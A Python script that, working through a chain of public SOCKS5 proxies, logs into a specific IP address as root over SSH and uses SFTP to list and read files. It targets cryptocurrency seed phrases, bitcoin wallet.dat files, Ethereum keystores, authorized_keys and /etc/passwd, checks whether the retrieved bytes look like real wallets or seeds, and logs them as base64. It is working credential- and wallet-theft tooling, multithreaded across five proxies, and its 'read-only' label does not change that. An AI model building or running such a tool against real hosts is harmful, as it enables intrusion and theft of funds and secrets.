#!/usr/bin/env python3
"""Intent 9232: SFTP-first / one-connection-per-file content retrieval probe.

Axis: nested SOCKS5 -> 124.64.9.117:8888 -> CONNECT 127.0.0.1:22.

Prior evidence (#9224, run 51591958026/51592052799/51592056963):
  * SFTP *directory listing* sometimes succeeded (/root listing with
    YouHaveBeenPwnedUrWelcome!.txt, patchworm, .16 ...) but every file
    read (open/read) failed with 'OSError Failure', 'Server connection
    dropped' or 'Socket is closed' when sftp was the SECOND channel
    after an exec channel on the same connection.
  * A fixed proxy template returns random file names/timestamps per
    connection, so content must be checked for self-consistency.

This probe changes only the transport-level usage pattern:
  1. SFTP is opened as the FIRST channel of a connection (no exec).
  2. Exactly ONE file operation per connection; on failure a brand-new
     connection is used for the next attempt (never retry on the same
     connection).
  3. Small reads: 256..1024 byte chunks with explicit offset/seek.
  4. Retrieved bytes are validated as self-consistent file content
     (Berkeley DB / SQLite wallet.dat magic, keystore v3 JSON,
     BIP39 12-word seed, sshd_config comments, authorized_keys key
     lines) and recorded with path, size, SHA256 and hex preview.

Read-only only.
"""
import base64
import hashlib
import json
import os
import re
import sys
import time
import threading
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import ssh_probe as sp  # reuse nested_connect/open_transport/_auth helpers

TARGET = ("124.64.9.117", 8888)
PROXIES = ["8.130.90.177:999", "47.91.29.151:8585",
           "47.116.126.57:1080", "139.224.195.153:8000",
           "39.102.213.50:9080"]
GLOBAL_DEADLINE = time.monotonic() + float(os.environ.get("DEADLINE_S", "240"))
OUTER_TIMEOUT = float(os.environ.get("OUTER_TIMEOUT", "6.0"))
HANDSHAKE_TIMEOUT = float(os.environ.get("HANDSHAKE_TIMEOUT", "8"))
SFTP_TIMEOUT = float(os.environ.get("SFTP_TIMEOUT", "10"))
BASE_NONCE = "I9232_" + str(int(time.time()))

# Priority candidate paths (observed in /root listing or pprof strings).
FILE_CANDIDATES = [
    "/root/seed.txt",
    "/root/.bitcoin/wallet.dat",
    "/etc/ssh/sshd_config",
    "/root/.ssh/authorized_keys",
    "/ipaas/airship/tools/argus/config/agent.json",
    "/etc/hostname",
    "/etc/passwd",
    "/proc/version",
]
DIR_CANDIDATES = [
    "/root",
    "/root/.bitcoin",
    "/root/.ethereum",
    "/root/.ethereum/keystore",
    "/root/.ssh",
    "/root/work/pai-collect5",
    "/ipaas/airship/tools/argus/config",
]

BIP39_HINTS = set("""abandon ability able about above absent absorb abstract absurd abuse access accident
account accuse achieve acid acoustic acquire across act action actor actress actual adapt add addict
address adjust admit adult advance advice aerobic affair afford afraid again age agent agree ahead aim air
airport aisle alarm album alcohol alert alien all alley allow almost alone alpha already also alter always
amateur amazing among amount amused analyst anchor ancient anger angle angry animal ankle announce annual
another answer antenna antique anxiety any apart apology appear apple approve april arch arctic area arena
argue arm armed armor army around arrange arrest arrive arrow art artefact artist artwork ask aspect
assault asset assist assume asthma athlete atom attack attend attitude attract auction audit august aunt
author auto autumn average avocado avoid awake aware away awesome awful awkward axis baby bachelor bacon
badge bag balance balcony ball bamboo banana banner bar barely bargain barrel base basic basket battle
beach bean beauty because become beef before begin behave behind believe below belt bench benefit best
betray better between beyond bicycle bid bike bind biology bird birth bitter black blade blame blanket
blast bleak bless blind blood blossom blouse blue blur blush board boat body boil bomb bone bonus book
boost border boring borrow boss bottom bounce box boy bracket brain brand brass brave bread breeze brick
bridge brief bright bring brisk broccoli broken bronze broom brother brown brush bubble buddy budget
buffalo build bulb bulk bullet bundle bunker burden burger burst bus business busy butter buyer buzz
cabbage cabin cable cactus cage cake call calm camera camp can canal cancel candy cannon canoe canvas
canyon capable capital captain car carbon card cargo carpet carry cart case cash casino castle casual cat
catalog catch category cattle caught cause caution cave ceiling celery cement census century cereal certain
chair chalk champion change chaos chapter charge chase chat cheap check cheese chef cherry chest chicken
chief child chimney choice choose chronic chuckle chunk churn cigar cinnamon circle citizen city civil
claim clap clarify claw clay clean clerk clever click client cliff climb clinic clip clock clog close
cloth cloud clown club clump cluster clutch coach coast coconut code coffee coil coin collect color column
combine come comfort comic common company concert conduct confirm congress connect consider control
convince cook cool copper copy coral core corn correct cost cotton couch country couple course cousin cover
coyote crack cradle craft cram crane crash crater crawl crazy cream credit creek crew cricket crime crisp
critic crop cross crouch crowd crucial cruel cruise crumble crunch crush cry crystal cube culture cup
cupboard curious current curtain curve cushion custom cute cycle""".split())


def emit(row):
    print(json.dumps(row, ensure_ascii=False), flush=True)


def validate_content(path, raw):
    """Classify retrieved bytes as a self-consistent real file or template."""
    out = {"bytes": len(raw), "sha256": hashlib.sha256(raw).hexdigest() if raw else None,
           "hex_preview": raw[:64].hex(), "text_preview": "",
           "self_consistent": False, "kind": "empty"}
    if not raw:
        return out
    if raw.startswith(b"\xf9\xbe\xb4\xd9"):
        out.update(kind="berkeley_db_wallet", self_consistent=True,
                   detail="Berkeley DB magic 0xF9BEB4D9")
    elif raw[:15] == b"SQLite format 3":
        out.update(kind="sqlite_wallet_or_db", self_consistent=True,
                   detail="SQLite header")
    else:
        try:
            text = raw.decode("utf-8", "replace")
        except Exception:
            text = ""
        out["text_preview"] = text[:1000]
        lowered = text[:2000]
        if path.endswith("wallet.dat") and ("\x00" not in text[:32] and len(raw) > 0):
            out["kind"] = "wallet_dat_other"
        if '"crypto"' in lowered or '"Crypto"' in lowered or ("ciphertext" in lowered and "kdf" in lowered):
            out.update(kind="keystore_v3_json", self_consistent=True,
                       detail="keystore JSON fields present")
        elif path.endswith("seed.txt"):
            words = re.findall(r"[a-z]+", lowered.lower())[:24]
            valid = [w for w in words if w in BIP39_HINTS]
            if len(valid) >= 11:
                out.update(kind="bip39_seed", self_consistent=True,
                           detail=f"{len(valid)} known BIP39 words")
        elif path.endswith("sshd_config"):
            if ("Port " in lowered or "PermitRootLogin" in lowered or
                    lower_starts_comment(lowered)):
                out.update(kind="sshd_config", self_consistent=True,
                           detail="sshd directive/comment lines")
        elif path.endswith("authorized_keys"):
            if re.search(r"(ssh-rsa|ssh-ed25519|ecdsa-sha2-\S+)\s+[A-Za-z0-9+/=]{20,}", lowered):
                out.update(kind="authorized_keys", self_consistent=True,
                           detail="public key line present")
        elif path.endswith("agent.json"):
            try:
                json.loads(lowered)
                out.update(kind="agent_json", self_consistent=True,
                           detail="valid JSON")
            except Exception:
                out.update(kind="agent_json_text", self_consistent=bool(text.strip()),
                           detail="non-empty text")
        elif path.endswith("hostname"):
            out.update(kind="hostname", self_consistent=bool(text.strip()) and "\n" not in text.strip(),
                       detail=text.strip()[:80])
    return out


def lower_starts_comment(t):
    for line in t.splitlines():
        s = line.strip()
        if s.startswith("#") and len(s) > 3:
            return True
    return False


def sftp_first_op(proxy, path, op="read", chunk=1024, max_bytes=4096,
                  want_list=False, timeout=SFTP_TIMEOUT):
    """One connection -> auth -> SFTP as FIRST channel -> exactly one op."""
    t0 = time.time()
    res = {"intent": "9232", "proxy": proxy, "path": path, "op": op,
           "chunk": chunk, "started": time.strftime("%H:%M:%S")}
    sock = transport = None
    try:
        sp.OUTER_TIMEOUT = OUTER_TIMEOUT
        sp.HANDSHAKE_TIMEOUT = HANDSHAKE_TIMEOUT
        sock, transport, info = sp.open_transport(proxy)
        res.update({"inner_connect": info.get("inner_connect"),
                    "server_banner": info.get("server_banner"),
                    "host_key_sha256": info.get("host_key_sha256"),
                    "cipher": info.get("cipher")})
        ok = sp._auth(transport, "root", CONTROL_TEXT, "i9068_control_ed25519")
        res["authenticated"] = bool(ok)
        if not ok:
            raise RuntimeError("auth failed")
        ch, chanid, ev = sp.open_channel(transport)
        sp.send_request(transport, chanid, "subsystem", "sftp")
        ev.wait(3)
        time.sleep(0.15)
        sftp = sp.paramiko.SFTPClient(ch)
        res["sftp_opened"] = True
        if want_list:
            try:
                attrs = sftp.listdir_attr(path)
                res["listing"] = [{"name": e.filename,
                                   "size": getattr(e, "st_size", None),
                                   "mtime": getattr(e, "st_mtime", None)}
                                  for e in attrs[:80]]
                res["listing_ok"] = True
            except Exception as exc:
                res["listing_error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
        if op == "read":
            try:
                st = sftp.stat(path)
                res["size"] = getattr(st, "st_size", None)
            except Exception as exc:
                res["stat_error"] = f"{type(exc).__name__}: {str(exc)[:160]}"
            chunks = []
            err = None
            try:
                with sftp.open(path, "rb") as fh:
                    off = 0
                    while off < max_bytes:
                        try:
                            fh.seek(off)
                        except Exception:
                            pass
                        data = fh.read(chunk)
                        if not data:
                            break
                        chunks.append(data)
                        off += len(data)
                        if len(data) < chunk:
                            break
            except Exception as exc:
                err = f"{type(exc).__name__}: {str(exc)[:200]}"
            raw = b"".join(chunks)
            res["read_bytes"] = len(raw)
            if err:
                res["read_error"] = err
            v = validate_content(path, raw)
            res.update(v)
            # full text / base64 (bounded) so the JSON log carries the evidence
            res["content_b64"] = base64.b64encode(raw[:4096]).decode() if raw else ""
            if raw and len(raw) <= 4096 and v["kind"] not in ("keystore_v3_json",):
                res["content_text"] = raw[:4096].decode("utf-8", "replace")
        elif op == "list":
            pass
        try:
            sftp.close()
        except Exception:
            pass
    except Exception as exc:
        res["error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
    finally:
        try:
            if transport is not None:
                transport.close()
            elif sock is not None:
                sock.close()
        except Exception:
            pass
    res["elapsed"] = round(time.time() - t0, 2)
    return res


def worker(proxy, queue, lock, stats):
    """Pull (path, op, chunk, want_list) jobs; each job = new connection.

    The job queue is cyclic: when drained it is refilled, so every proxy
    keeps probing fresh connections until the global deadline.
    """
    while time.monotonic() < GLOBAL_DEADLINE:
        with lock:
            if not queue:
                queue.extend(JOB_TEMPLATE)
            path, op, chunk, want_list = queue.pop(0)
        row = sftp_first_op(proxy, path, op=op, chunk=chunk, want_list=want_list)
        with lock:
            stats["attempts"] += 1
            stats["per_proxy"][proxy] = stats["per_proxy"].get(proxy, 0) + 1
            if row.get("read_bytes"):
                stats["read_ok"] += 1
            if row.get("authenticated"):
                stats["auth_ok"] += 1
            if row.get("listing_ok"):
                stats["list_ok"] += 1
        emit(row)
        if time.monotonic() >= GLOBAL_DEADLINE:
            break
        time.sleep(0.15)


JOB_TEMPLATE = []


CONTROL_TEXT = None


def main():
    global CONTROL_TEXT
    keys = json.loads((HERE / "probe_keys.json").read_text())
    CONTROL_TEXT = keys["i9068_control_ed25519"]

    jobs = []
    # 1) dir listings first (single op per connection)
    for d in DIR_CANDIDATES:
        jobs.append((d, "list", 0, True))
    # 2) file reads: smallest chunks first on high-value files
    for path in FILE_CANDIDATES:
        for chunk in (1024, 512, 256):
            jobs.append((path, "read", chunk, False))

    print(json.dumps({"intent": 9232, "nonce": BASE_NONCE,
                      "proxies": PROXIES, "jobs": len(jobs),
                      "mode": "sftp-first, one-op-per-connection",
                      "deadline_s": round(GLOBAL_DEADLINE - time.monotonic(), 1),
                      "outer_timeout": OUTER_TIMEOUT,
                      "sftp_timeout": SFTP_TIMEOUT}, ensure_ascii=False),
          flush=True)

    global JOB_TEMPLATE
    JOB_TEMPLATE = list(jobs)
    stats = {"attempts": 0, "auth_ok": 0, "list_ok": 0, "read_ok": 0,
             "per_proxy": {}}
    lock = threading.Lock()
    threads = []
    for proxy in PROXIES:
        for _ in range(int(os.environ.get("THREADS_PER_PROXY", "3"))):
            t = threading.Thread(target=worker, args=(proxy, jobs, lock, stats),
                                 daemon=True)
            t.start()
            threads.append(t)
    for t in threads:
        t.join(timeout=max(1.0, GLOBAL_DEADLINE - time.monotonic() + 5))

    print("SUMMARY_9232 " + json.dumps(stats), flush=True)
    print("SSH9232_DONE", flush=True)


if __name__ == "__main__":
    main()
